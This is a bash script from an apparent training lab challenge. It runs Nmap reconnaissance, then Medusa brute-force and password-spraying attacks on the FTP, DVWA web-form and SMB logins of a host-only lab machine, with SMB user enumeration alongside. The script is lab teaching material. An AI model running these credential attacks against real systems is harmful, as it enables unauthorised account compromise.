#!/usr/bin/env bash
# =============================================================================
# Script de Comandos do Laboratório - Desafio DIO Medusa Brute Force
# AVISO ÉTICO: Uso exclusivo em laboratório isolado (ex: VirtualBox Host-Only)
# =============================================================================

TARGET_IP="192.168.56.102"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[+] Iniciando reconhecimento com Nmap em ${TARGET_IP}..."
nmap -sV -p 21,80,445 ${TARGET_IP}

echo "[+] Cenário 1: Força Bruta em FTP"
medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M ftp -t 4

echo "[+] Cenário 2: Força Bruta em Formulário Web (DVWA)"
medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M web-form -m FORM:"dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m FORM-METHOD:GET -m COOKIE:"PHPSESSID=<SEU_PHPSESSID>; security=low"

echo "[+] Cenário 3: Password Spraying / Força Bruta em SMB"
enum4linux -U ${TARGET_IP}
nmap -p 445 --script smb-enum-users ${TARGET_IP}
medusa -h ${TARGET_IP} -U ${USERS} -P ${PASSWORDS} -M smbnt -t 4
